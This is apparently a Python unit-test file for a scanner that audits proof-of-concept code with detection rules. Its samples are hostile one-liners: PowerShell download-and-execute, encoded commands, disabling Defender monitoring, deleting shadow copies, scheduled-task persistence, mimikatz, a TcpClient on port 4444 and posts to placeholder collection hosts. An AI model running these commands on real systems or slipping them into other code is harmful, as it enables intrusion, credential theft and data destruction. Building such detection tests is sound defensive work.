from __future__ import annotations

import unittest

from pocaudit.model import CATEGORY_ORDER, SEVERITY_ORDER
from pocaudit.rules import RULES, compile_pattern, validate_rules
from pocaudit.scanner import scan_text


class RuleTests(unittest.TestCase):
    def test_rules_validate(self) -> None:
        validate_rules()

    def test_rule_ids_are_unique(self) -> None:
        ids = [rule.id for rule in RULES]
        self.assertEqual(len(ids), len(set(ids)))

    def test_rule_metadata_is_known(self) -> None:
        for rule in RULES:
            self.assertIn(rule.severity, SEVERITY_ORDER, rule.id)
            self.assertIn(rule.category, CATEGORY_ORDER, rule.id)
            self.assertTrue(rule.title.strip(), rule.id)
            self.assertTrue(rule.description.strip(), rule.id)

    def test_every_rule_matches_its_sample(self) -> None:
        samples = {
            "NEM-001": "GET /(X(A))/ HTTP/1.1",
            "NEM-002": "C:/Windows/WinSxS/x86_netfx4-aspnet_webadmin/default.aspx",
            "NEM-003": "payload \u201c value \u2028 end",
            "NEM-004": "body NEMESIIS-RCE:host",
            "CMD-001": 'CreateObject("WScript.Shell")',
            "CMD-002": "cmd.exe /c whoami",
            "CMD-003": "subprocess.run(['whoami'])",
            "CMD-004": "exec('print(1)')",
            "CMD-005": "X-Cmd: whoami",
            "CMD-006": "Invoke-Expression $payload",
            "REM-001": "TcpClient('192.0.2.1', 4444)",
            "REM-002": "socket.socket(); server.listen(1)",
            "MULTI-001": "ThreadPoolExecutor(max_workers=4)",
            "PERS-001": "schtasks /create /tn updater /tr cmd.exe",
            "CRED-001": "mimikatz",
            "EVAS-001": "Set-MpPreference -DisableRealtimeMonitoring $true",
            "EXFIL-001": "requests.post('https://example.org/collect', data=x)",
            "EXFIL-002": "https://webhook.site/00000000-0000-0000-0000-000000000000",
            "DL-001": "IEX (New-Object Net.WebClient).DownloadString('https://example.org/a')",
            "IMPACT-001": "vssadmin delete shadows /all /quiet",
            "OBF-001": "powershell -nop -EncodedCommand SQBFAFgA",
            "OBF-002": '"' + "A" * 200 + '"',
            "GUARD-001": "requires --confirm-authorized before sending",
            "GUARD-002": "supports --dry-run",
            "GUARD-003": "one explicit target only",
        }
        self.assertEqual(set(samples), {rule.id for rule in RULES})
        for rule_id, text in samples.items():
            findings = scan_text("sample.py", text)
            self.assertIn(rule_id, {finding.rule_id for finding in findings}, rule_id)

    def test_function_names_do_not_look_like_dynamic_execution(self) -> None:
        findings = scan_text(
            "sample.py",
            "def cmd_exec(value):\n    return value\n"
            "def payload_exec(value):\n    return value\n"
            "def execute(value):\n    return value\n",
        )
        self.assertNotIn("CMD-004", {finding.rule_id for finding in findings})

    def test_compile_pattern_is_cached(self) -> None:
        first = compile_pattern("abc")
        second = compile_pattern("abc")
        self.assertIs(first, second)


if __name__ == "__main__":
    unittest.main()
